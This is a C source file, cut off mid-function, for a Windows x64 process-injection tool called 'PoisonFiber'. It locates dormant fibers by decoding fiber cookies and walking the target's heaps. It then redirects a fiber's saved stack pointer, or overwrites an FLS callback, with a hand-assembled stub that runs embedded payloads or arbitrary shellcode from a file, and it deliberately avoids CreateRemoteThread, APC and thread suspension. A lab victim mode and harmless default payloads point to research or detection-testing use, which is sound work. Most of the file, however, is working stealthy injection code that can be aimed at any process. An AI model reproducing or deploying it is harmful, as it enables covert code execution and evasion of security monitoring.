/*
 * Technique 11: PoisonFiber - remote fiber injection
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *     (no PROCESS_CREATE_THREAD, no suspend/context-set, no APC)
 *   Enumerate target threads; read TEB->SameTebFlags (HasFiberData) and
 *   TEB->NtTib.FiberData to locate a thread currently running on a fiber.
 *   Derive the process-wide fiber cookie from the running fiber object:
 *       base_cookie = XoredCookie ^ StackBase ^ FiberObjectAddress
 *   Enumerate the target's NT heaps, decode _HEAP_ENTRY headers, locate
 *   0x530-byte heap blocks, and validate dormant fiber objects by checking
 *   that reconstructed XoredCookie == heapBlock + 0x10.
 *   Dormant fiber redirect:
 *     The dormant fiber's saved CONTEXT.Rsp is decremented by 8 and the
 *     address of a wrapper stub is written to the new top of stack. When the
 *     target switches to that fiber, SwitchToFiber's restore `ret` pops the
 *     stub address and runs it. The stub saves/restores registers and flags,
 *     calls the payload, writes a completion marker, and returns to the
 *     original resumption path so the fiber's normal code continues.
 *   FLS callback path (--mode fls):
 *     Follow the remote fiber/TEB FLS data linked list to GLOBAL_FLS_DATA,
 *     locate the FLS callback table, overwrite a chosen user callback with
 *     the same wrapper stub, and wait for the target to free the FLS index,
 *     delete the fiber, or exit the thread. The original callback pointer is
 *     restored when it is still in place after execution.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for payload execution (default 5000)
 *   --mode <name>         redirect (default) or fls (FLS user callback overwrite)
 *   --fls-index <index>   explicit FLS index for --mode fls (default: auto-select)
 *   --fiber-address <hex> explicit dormant fiber object address for --mode redirect
 *   --thread-id <tid>     select a specific target thread using fibers
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: fiber (default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               200
#define COMPLETION_MARKER       0x4B524E4DUL /* "MNRK" little-endian */
#define SHELL_OFFSET            0x100u
#define FIBER_OBJECT_SIZE       0x530u
#define HEAP_GRANULARITY        0x10u
#define MAX_HEAP_SCAN_BYTES     (128u * 1024u * 1024u)
#define MAX_DORMANT_FIBERS      512
#define MAX_FIBER_THREADS       256
#define MAX_FLS_LIST_NODES      256
#define MAX_FLS_ENTRIES         8192

#define VICTIM_FIBER_SWITCH_MS  1200u
#define VICTIM_FLS_TRIGGER_MS   2500u
#define VICTIM_FIBER_DWELL_MS   250u
#define VICTIM_PRIMARY_DWELL_MS 200u

#define TEB_OFF_FIBER_DATA      0x20ULL
#define TEB_OFF_SAME_TEB_FLAGS  0x17EEULL
#define TEB_OFF_FLS_DATA        0x17C8ULL
#define TEB_HAS_FIBER_DATA      0x0004u
#define PEB_OFF_NUM_HEAPS       0xE8ULL
#define PEB_OFF_PROCESS_HEAPS   0xF0ULL

#define FIBER_OFF_STACK_BASE    0x10
#define FIBER_OFF_STACK_LIMIT   0x18
#define FIBER_OFF_DEALLOC_STACK 0x20
#define FIBER_OFF_CONTEXT_RSP   (0x30 + 0x98)
#define FIBER_OFF_CONTEXT_RIP   (0x30 + 0xF8)
#define FIBER_OFF_FLS_DATA      0x510
#define FIBER_OFF_XORED_COOKIE  0x520

#define HEAP_OFF_ENCODE_MASK    0x7CULL
#define HEAP_OFF_ENCODING       0x80ULL
#define HEAP_SEG_SIGNATURE      0xFFEEFFEEUL
#define SEGMENT_HEAP_SIGNATURE  0xDDEEDDEEUL

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_BUFFER_TOO_SMALL
#define STATUS_BUFFER_TOO_SMALL    ((NTSTATUS)0xC0000023L)
#endif
#ifndef FLS_OUT_OF_INDEXES
#define FLS_OUT_OF_INDEXES ((DWORD)0xFFFFFFFF)
#endif

typedef NTSTATUS (NTAPI *pNtQueryInformationThread)(
    HANDLE ThreadHandle, THREADINFOCLASS ThreadInformationClass,
    PVOID ThreadInformation, ULONG ThreadInformationLength,
    PULONG ReturnLength);
typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
    HANDLE ProcessHandle, PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength,
    PULONG ReturnLength);

typedef struct _THREAD_BASIC_INFORMATION_LOCAL {
    NTSTATUS  ExitStatus;
    PVOID     TebBaseAddress;
    CLIENT_ID ClientId;
    KAFFINITY AffinityMask;
    KPRIORITY Priority;
    KPRIORITY BasePriority;
} THREAD_BASIC_INFORMATION_LOCAL;

typedef struct _RTL_OSVERSIONINFOW_LOCAL {
    ULONG dwOSVersionInfoSize;
    ULONG dwMajorVersion;
    ULONG dwMinorVersion;
    ULONG dwBuildNumber;
    ULONG dwPlatformId;
    WCHAR szCSDVersion[128];
} RTL_OSVERSIONINFOW_LOCAL;
typedef LONG (WINAPI *pRtlGetVersion)(RTL_OSVERSIONINFOW_LOCAL *);

typedef struct _FIBER_THREAD_INFO {
    DWORD   tid;
    ULONG64 teb;
    ULONG64 fiber_addr;
    BYTE    fiber_raw[FIBER_OBJECT_SIZE];
    ULONG64 base_cookie;
} FIBER_THREAD_INFO;

typedef struct _FIBER_CANDIDATE {
    ULONG64 addr;
    BYTE    raw[FIBER_OBJECT_SIZE];
} FIBER_CANDIDATE;

typedef struct _FLS_CALLBACK_ENTRY {
    DWORD   index;
    DWORD   chunk_index;
    DWORD   slot;
    ULONG64 entry_addr;
    ULONG64 callback;
} FLS_CALLBACK_ENTRY;

typedef struct _FLS_TABLE {
    ULONG64           global_addr;
    ULONG64           stride;
    FLS_CALLBACK_ENTRY *entries;
    int               count;
    int               cap;
} FLS_TABLE;

typedef enum {
    INJECT_MODE_REDIRECT = 0,
    INJECT_MODE_FLS = 1
} InjectMode;

typedef enum {
    VICTIM_MODE_FIBER = 0
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQueryInformationThread g_pNtQueryInformationThread = NULL;
static pNtQueryInformationProcess g_pNtQueryInformationProcess = NULL;
static DWORD g_windows_build = 0;

static LPVOID g_victim_primary_fiber = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--mode redirect|fls] [--fls-index INDEX]\n"
        "       %*s [--fiber-address HEX] [--thread-id TID]\n"
        "       %*s [--victim-mode fiber] [--keep-victim]\n"
        "\n"
        "mechanism:\n"
        "  PoisonFiber remote fiber injection. Enumerates target threads and reads\n"
        "  TEB->SameTebFlags (HasFiberData) plus TEB->NtTib.FiberData, derives the\n"
        "  process fiber cookie, then scans the target's NT heap blocks for 0x530-byte\n"
        "  fiber objects and validates dormant fibers via XoredCookie/StackBase.\n"
        "  redirect mode (default) decrements a dormant fiber CONTEXT.Rsp by 8 and\n"
        "  writes a register-preserving wrapper stub there; SwitchToFiber resumption\n"
        "  pops the stub, which calls the payload, writes a completion marker and\n"
        "  returns to the original fiber resumption path.\n"
        "  fls mode follows fiber/TEB FLS data to GLOBAL_FLS_DATA and overwrites a\n"
        "  user-defined FLS callback with the same wrapper stub, restoring the\n"
        "  original callback when possible after execution.\n"
        "preconditions:\n"
        "  same-user running x64 process with access rights PROCESS_VM_OPERATION |\n"
        "  PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION |\n"
        "  SYNCHRONIZE and at least one thread with HasFiberData set. The target\n"
        "  must actually schedule dormant fibers (redirect) or free FLS slots / delete\n"
        "  fibers / exit the thread (fls). Structure offsets are for x64 Windows 10/11\n"
        "  (Fiber object 0x530 bytes, CONTEXT.Rsp at +0xC8, TEB SameTebFlags 0x17EE,\n"
        "  FLS callback stride 0x18 on build >= 22000 and 0x10 on older builds).\n"
        "  No CreateRemoteThread, thread suspension/context-set, or APC is used.\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode fiber (default) converts the main thread to a fiber, creates\n"
        "  a secondary fiber that sleeps and switches back, and allocates a user FLS\n"
        "  callback slot. It waits 1200 ms before the first switch and frees the FLS\n"
        "  index at 2500 ms so both triggers are deterministic for tests.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID]. The injector enumerates target threads,\n"
        "  validates HasFiberData, scans NT heaps for dormant fiber objects, and fails\n"
        "  cleanly if no fiber thread / dormant fiber / FLS callback table is present.\n"
        "  --fiber-address HEX selects a specific dormant fiber object for redirect;\n"
        "  --fls-index INDEX selects a specific FLS callback slot for fls mode.\n"
        "cleanup:\n"
        "  on completion the wrapper has returned to the original fiber flow; after a\n"
        "  settle window the staged stub/shellcode and marker buffers are freed and the\n"
        "  saved CONTEXT.Rsp / FLS callback pointer are restored when still modified.\n"
        "  On timeout, a still-pending redirect is restored best-effort; staged buffers\n"
        "  are left allocated if a delayed trigger may still reference them. Spawned\n"
        "  victims are terminated unless --keep-victim is given.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static ULONGLONG align_up_u64(ULONGLONG v, ULONGLONG a)
{
    return (v + a - 1) & ~(a - 1);
}

static DWORD rd_u32(const BYTE *p)
{
    DWORD v;
    memcpy(&v, p, sizeof(v));
    return v;
}

static WORD rd_u16(const BYTE *p)
{
    WORD v;
    memcpy(&v, p, sizeof(v));
    return v;
}

static ULONG64 rd_u64(const BYTE *p)
{
    ULONG64 v;
    memcpy(&v, p, sizeof(v));
    return v;
}

static BOOL is_canonical_user_ptr(ULONG64 v)
{
    return v >= 0x10000ULL && v <= 0x00007FFFFFFFFFFFULL;
}

static BOOL read_remote(HANDLE h_proc, ULONG64 addr, void *buf, SIZE_T size)
{
    SIZE_T got = 0;
    if (!is_canonical_user_ptr(addr)) {
        return FALSE;
    }
    if (!ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)addr, buf, size, &got)) {
        return FALSE;
    }
    return got == size;
}

static BOOL read_remote_u32(HANDLE h_proc, ULONG64 addr, DWORD *out)
{
    return read_remote(h_proc, addr, out, sizeof(*out));
}

static BOOL read_remote_u64(HANDLE h_proc, ULONG64 addr, ULONG64 *out)
{
    return read_remote(h_proc, addr, out, sizeof(*out));
}

static BOOL region_is_executable(HANDLE h_proc, ULONG64 addr)
{
    MEMORY_BASIC_INFORMATION mbi;
    DWORD prot;
    if (!is_canonical_user_ptr(addr)) {
        return FALSE;
    }
    if (VirtualQueryEx(h_proc, (LPCVOID)(ULONG_PTR)addr, &mbi, sizeof(mbi)) != sizeof(mbi)) {
        return FALSE;
    }
    if (mbi.State != MEM_COMMIT) {
        return FALSE;
    }
    prot = mbi.Protect & 0xFF;
    if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) {
        return FALSE;
    }
    return prot == PAGE_EXECUTE || prot == PAGE_EXECUTE_READ ||
           prot == PAGE_EXECUTE_READWRITE || prot == PAGE_EXECUTE_WRITECOPY;
}

static BOOL region_is_writable(HANDLE h_proc, ULONG64 addr)
{
    MEMORY_BASIC_INFORMATION mbi;
    DWORD prot;
    if (!is_canonical_user_ptr(addr)) {
        return FALSE;
    }
    if (VirtualQueryEx(h_proc, (LPCVOID)(ULONG_PTR)addr, &mbi, sizeof(mbi)) != sizeof(mbi)) {
        return FALSE;
    }
    if (mbi.State != MEM_COMMIT) {
        return FALSE;
    }
    if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) {
        return FALSE;
    }
    prot = mbi.Protect & 0xFF;
    return prot == PAGE_READWRITE || prot == PAGE_EXECUTE_READWRITE ||
           prot == PAGE_WRITECOPY || prot == PAGE_EXECUTE_WRITECOPY;
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    pRtlGetVersion pRtlGetVersionFn = NULL;
    RTL_OSVERSIONINFOW_LOCAL osver;

    if (h_ntdll) {
        g_pNtQueryInformationThread =
            (pNtQueryInformationThread)(void *)GetProcAddress(h_ntdll, "NtQueryInformationThread");
        g_pNtQueryInformationProcess =
            (pNtQueryInformationProcess)(void *)GetProcAddress(h_ntdll, "NtQueryInformationProcess");
        pRtlGetVersionFn = (pRtlGetVersion)(void *)GetProcAddress(h_ntdll, "RtlGetVersion");
    }
    if (pRtlGetVersionFn) {
        ZeroMemory(&osver, sizeof(osver));
        osver.dwOSVersionInfoSize = sizeof(osver);
        if (pRtlGetVersionFn(&osver) == 0) {
            g_windows_build = osver.dwBuildNumber;
        }
    }
}

/* Duplicate a standard handle so it can be inherited by the victim process. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    (void)mode;
    return L"fiber";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static int g_victim_secondary_warmed = 0;

static VOID CALLBACK victim_fiber_entry(PVOID param)
{
    (void)param;
    if (!g_victim_secondary_warmed) {
        g_victim_secondary_warmed = 1;
        Sleep(10);
        SwitchToFiber(g_victim_primary_fiber);
    }
    for (;;) {
        Sleep(VICTIM_FIBER_DWELL_MS);
        SwitchToFiber(g_victim_primary_fiber);
    }
}

static VOID WINAPI victim_fls_callback(PVOID data)
{
    (void)data;
    printf("[*] victim: original user FLS callback invoked\n");
    fflush(stdout);
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG start = GetTickCount64();
    ULONGLONG deadline = start + (ULONGLONG)wait_ms;
    LPVOID primary;
    LPVOID secondary;
    DWORD fls_index = FLS_OUT_OF_INDEXES;
    int fls_freed = 0;
    int switched = 0;

    (void)mode;

    primary = ConvertThreadToFiber(NULL);
    if (!primary) {
        fprintf(stderr, "[-] victim ConvertThreadToFiber failed (error %lu)\n", GetLastError());
        return 1;
    }
    g_victim_primary_fiber = primary;

    /* Commit a generous stack for the secondary fiber so payloads that call
     * deeper Win32 paths (e.g. exit_error -> ExitProcess teardown) do not run
     * off the initial one-page fiber stack before the fiber has grown it. */
    secondary = CreateFiberEx(0x10000, 0x100000, 0, victim_fiber_entry, NULL);
    if (!secondary) {
        fprintf(stderr, "[-] victim CreateFiberEx failed (error %lu)\n", GetLastError());
        return 1;
    }

    fls_index = FlsAlloc(victim_fls_callback);
    if (fls_index != FLS_OUT_OF_INDEXES) {
        FlsSetValue(fls_index, (PVOID)(ULONG_PTR)0x56494354ULL);
    } else {
        fls_index = FLS_OUT_OF_INDEXES;
    }

    /* Run the secondary fiber once so it is a started dormant fiber (saved by
     * SwitchToFiber) before the injector scans the process. */
    SwitchToFiber(secondary);
    start = GetTickCount64();
    deadline = start + (ULONGLONG)wait_ms;

    printf("[*] victim mode=fiber: primary=0x%llx secondary=0x%llx fls_index=%lu "
           "fls_callback=0x%p (switches at %u ms, FLS trigger at %u ms)\n",
           (unsigned long long)(ULONG_PTR)primary,
           (unsigned long long)(ULONG_PTR)secondary,
           (unsigned long)fls_index, (void *)victim_fls_callback,
           (unsigned)VICTIM_FIBER_SWITCH_MS, (unsigned)VICTIM_FLS_TRIGGER_MS);
    fflush(stdout);

    while (GetTickCount64() < deadline) {
        ULONGLONG now = GetTickCount64();

        if (fls_index != FLS_OUT_OF_INDEXES && !fls_freed &&
            now >= start + (ULONGLONG)VICTIM_FLS_TRIGGER_MS) {
            if (FlsFree(fls_index)) {
                fls_freed = 1;
                printf("[*] victim: called FlsFree(%lu) to trigger FLS callback cleanup\n",
                       (unsigned long)fls_index);
                fflush(stdout);
            } else {
                printf("[-] victim: FlsFree(%lu) failed (error %lu)\n",
                       (unsigned long)fls_index, GetLastError());
                fflush(stdout);
                fls_freed = 1;
            }
        }

        if (secondary && now >= start + (ULONGLONG)VICTIM_FIBER_SWITCH_MS) {
            SwitchToFiber(secondary);
            switched = 1;
            if (GetTickCount64() >= deadline) {
                break;
            }
            Sleep(VICTIM_PRIMARY_DWELL_MS);
        } else {
            Sleep(50);
        }
    }

    (void)switched;
    if (fls_index != FLS_OUT_OF_INDEXES && !fls_freed) {
        FlsFree(fls_index);
    }
    DeleteFiber(secondary);
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static void emit_bytes(BYTE *buf, size_t *off, const BYTE *bytes, size_t n)
{
    memcpy(buf + *off, bytes, n);
    *off += n;
}

static void emit_byte(BYTE *buf, size_t *off, BYTE b)
{
    buf[(*off)++] = b;
}

static void emit_u32le(BYTE *buf, size_t *off, DWORD v)
{
    buf[(*off)++] = (BYTE)(v & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 8) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 16) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 24) & 0xFF);
}

static void emit_u64le(BYTE *buf, size_t *off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[(*off)++] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

/* Build the x64 wrapper stub used by both dormant fiber stack redirection and
 * FLS callback overwrite. It enters like a normal x64 function (or as the ret
 * target of SwitchToFiber with the same alignment), saves RFLAGS and all 15
 * non-RSP GPRs, calls the payload without arguments, writes a completion
 * marker, restores every register and RFLAGS, and returns to the original
 * continuation address that was already on top of the stack. */
static size_t build_wrapper_stub(BYTE *buf, ULONG64 shell_addr, ULONG64 marker_addr)
{
    static const BYTE mov_rax[] = { 0x48, 0xB8 };
    static const BYTE call_rax[] = { 0xFF, 0xD0 };
    static const BYTE mov_dword_rax[] = { 0xC7, 0x00 };
    static const BYTE sub_rsp_28[] = { 0x48, 0x83, 0xEC, 0x28 };
    static const BYTE add_rsp_28[] = { 0x48, 0x83, 0xC4, 0x28 };
    static const BYTE push_regs[] = {
        0x50,             /* push rax */
        0x51,             /* push rcx */
        0x52,             /* push rdx */
        0x53,             /* push rbx */
        0x55,             /* push rbp */
        0x56,             /* push rsi */
        0x57,             /* push rdi */
        0x41, 0x50,       /* push r8  */
        0x41, 0x51,       /* push r9  */
        0x41, 0x52,       /* push r10 */
        0x41, 0x53,       /* push r11 */
        0x41, 0x54,       /* push r12 */
        0x41, 0x55,       /* push r13 */
        0x41, 0x56,       /* push r14 */
        0x41, 0x57        /* push r15 */
    };
    static const BYTE pop_regs[] = {
        0x41, 0x5F,       /* pop r15 */
        0x41, 0x5E,       /* pop r14 */
        0x41, 0x5D,       /* pop r13 */
        0x41, 0x5C,       /* pop r12 */
        0x41, 0x5B,       /* pop r11 */
        0x41, 0x5A,       /* pop r10 */
        0x41, 0x59,       /* pop r9  */
        0x41, 0x58,       /* pop r8  */
        0x5F,             /* pop rdi */
        0x5E,             /* pop rsi */
        0x5D,             /* pop rbp */
        0x5B,             /* pop rbx */
        0x5A,             /* pop rdx */
        0x59,             /* pop rcx */
        0x58              /* pop rax */
    };
    size_t off = 0;

    emit_byte(buf, &off, 0x9C); /* pushfq */
    emit_bytes(buf, &off, push_regs, sizeof(push_regs));
    emit_bytes(buf, &off, sub_rsp_28, sizeof(sub_rsp_28));
    emit_bytes(buf, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(buf, &off, shell_addr);
    emit_bytes(buf, &off, call_rax, sizeof(call_rax));
    emit_bytes(buf, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(buf, &off, marker_addr);
    emit_bytes(buf, &off, mov_dword_rax, sizeof(mov_dword_rax));
    emit_u32le(buf, &off, COMPLETION_MARKER);
    emit_bytes(buf, &off, add_rsp_28, sizeof(add_rsp_28));
    emit_bytes(buf, &off, pop_regs, sizeof(pop_regs));
    emit_byte(buf, &off, 0x9D); /* popfq */
    emit_byte(buf, &off, 0xC3); /* ret */
    return off;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_temp_file(DWORD pid, DWORD timeout_ms)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    WCHAR path[MAX_PATH + 64];

    if (!build_temp_file_path(path, sizeof(path) / sizeof(path[0]), pid)) {
        return FALSE;
    }
    for (;;) {
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

static BOOL validate_fiber_raw(ULONG64 addr, const BYTE *raw,
                               ULONG64 base_cookie, ULONG64 *reconstructed_out)
{
    ULONG64 stack_base = rd_u64(raw + FIBER_OFF_STACK_BASE);
    ULONG64 stack_limit = rd_u64(raw + FIBER_OFF_STACK_LIMIT);
    ULONG64 xored = rd_u64(raw + FIBER_OFF_XORED_COOKIE);
    ULONG64 reconstructed;

    if (!stack_base || !stack_limit || !xored) {
        return FALSE;
    }
    if (!is_canonical_user_ptr(stack_base) || !is_canonical_user_ptr(stack_limit)) {
        return FALSE;
    }
    if (stack_limit >= stack_base) {
        return FALSE;
    }
    reconstructed = xored ^ stack_base ^ base_cookie;
    if (reconstructed_out) {
        *reconstructed_out = reconstructed;
    }
    return reconstructed == addr;
}

static int collect_process_threads(DWORD pid, DWORD *tids, int max_tids)
{
    HANDLE snap;
    THREADENTRY32 te;
    BOOL more;
    int count = 0;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    ZeroMemory(&te, sizeof(te));
    te.dwSize = sizeof(te);
    more = Thread32First(snap, &te);
    while (more) {
        if (te.th32OwnerProcessID == pid) {
            if (count < max_tids) {
                tids[count] = te.th32ThreadID;
            }
            count++;
        }
        more = Thread32Next(snap, &te);
    }
    CloseHandle(snap);
    return count;
}

static int enumerate_fiber_threads(HANDLE h_proc, DWORD pid, DWORD target_tid,
                                   FIBER_THREAD_INFO **out)
{
    DWORD tids[1024];
    int tid_count;
    int i;
    FIBER_THREAD_INFO *list = NULL;
    int count = 0;
    int cap = 0;

    *out = NULL;
    tid_count = collect_process_threads(pid, tids, (int)(sizeof(tids) / sizeof(tids[0])));
    if (tid_count > (int)(sizeof(tids) / sizeof(tids[0]))) {
        tid_count = (int)(sizeof(tids) / sizeof(tids[0]));
    }

    for (i = 0; i < tid_count; i++) {
        HANDLE h_thread;
        THREAD_BASIC_INFORMATION_LOCAL tbi;
        NTSTATUS status;
        WORD same_flags = 0;
        ULONG64 teb = 0;
        ULONG64 fiber_addr = 0;
        BYTE raw[FIBER_OBJECT_SIZE];
        ULONG64 xored, stack_base, base_cookie;

        if (target_tid != 0 && tids[i] != target_tid) {
            continue;
        }
        h_thread = OpenThread(THREAD_QUERY_INFORMATION, FALSE, tids[i]);
        if (!h_thread) {
            h_thread = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, FALSE, tids[i]);
        }
        if (!h_thread) {
            continue;
        }
        if (!g_pNtQueryInformationThread) {
            CloseHandle(h_thread);
            continue;
        }
        ZeroMemory(&tbi, sizeof(tbi));
        status = g_pNtQueryInformationThread(h_thread,
                    (THREADINFOCLASS)0 /* ThreadBasicInformation */,
                    &tbi, sizeof(tbi), NULL);
        CloseHandle(h_thread);
        if (!NT_SUCCESS(status) || !tbi.TebBaseAddress) {
            continue;
        }
        teb = (ULONG64)(ULONG_PTR)tbi.TebBaseAddress;
        if (!read_remote(h_proc, teb + TEB_OFF_SAME_TEB_FLAGS,
                         &same_flags, sizeof(same_flags))) {
            continue;
        }
        if ((same_flags & TEB_HAS_FIBER_DATA) == 0) {
            continue;
        }
        if (!read_remote_u64(h_proc, teb + TEB_OFF_FIBER_DATA, &fiber_addr) ||
            !is_canonical_user_ptr(fiber_addr)) {
            continue;
        }
        if (!read_remote(h_proc, fiber_addr, raw, sizeof(raw))) {
            continue;
        }
        stack_base = rd_u64(raw + FIBER_OFF_STACK_BASE);
        xored = rd_u64(raw + FIBER_OFF_XORED_COOKIE);
        if (!stack_base || !xored) {
            continue;
        }
        base_cookie = xored ^ stack_base ^ fiber_addr;
        if (!validate_fiber_raw(fiber_addr, raw, base_cookie, NULL)) {
            continue;
        }

        if (count == cap) {
            int new_cap = cap ? cap * 2 : 4;
            FIBER_THREAD_INFO *new_list = (FIBER_THREAD_INFO *)realloc(
                list, (size_t)new_cap * sizeof(*list));
            if (!new_list) {
                free(list);
                return 0;
            }
            list = new_list;
            cap = new_cap;
        }
        ZeroMemory(&list[count], sizeof(list[count]));
        list[count].tid = tids[i];
        list[count].teb = teb;
        list[count].fiber_addr = fiber_addr;
        memcpy(list[count].fiber_raw, raw, sizeof(raw));
        list[count].base_cookie = base_cookie;
        count++;
    }

    *out = list;
    return count;
}

static BOOL is_excluded_fiber(ULONG64 addr, const FIBER_THREAD_INFO *threads, int thread_count)
{
    int i;
    for (i = 0; i < thread_count; i++) {
        if (threads[i].fiber_addr == addr) {
            return TRUE;
        }
    }
    return FALSE;
}

static void add_dormant_candidate(FIBER_CANDIDATE **list, int *count, int *cap,
                                  ULONG64 addr, const BYTE *raw)
{
    int i;
    if (*count >= MAX_DORMANT_FIBERS) {
        return;
    }
    for (i = 0; i < *count; i++) {
        if ((*list)[i].addr == addr) {
            return;
        }
    }
    if (*count == *cap) {
        int new_cap = *cap ? *cap * 2 : 8;
        FIBER_CANDIDATE *new_list = (FIBER_CANDIDATE *)realloc(
            *list, (size_t)new_cap * sizeof(**list));
        if (!new_list) {
            return;
        }
        *list = new_list;
        *cap = new_cap;
    }
    ZeroMemory(&(*list)[*count], sizeof((*list)[*count]));
    (*list)[*count].addr = addr;
    memcpy((*list)[*count].raw, raw, FIBER_OBJECT_SIZE);
    (*count)++;
}

static int scan_dormant_fibers(HANDLE h_proc, ULONG64 base_cookie,
                               const FIBER_THREAD_INFO *fiber_threads,
                               int fiber_thread_count,
                               FIBER_CANDIDATE **out,
                               ULONG64 *blocks_scanned_out,
                               int *heaps_scanned_out,
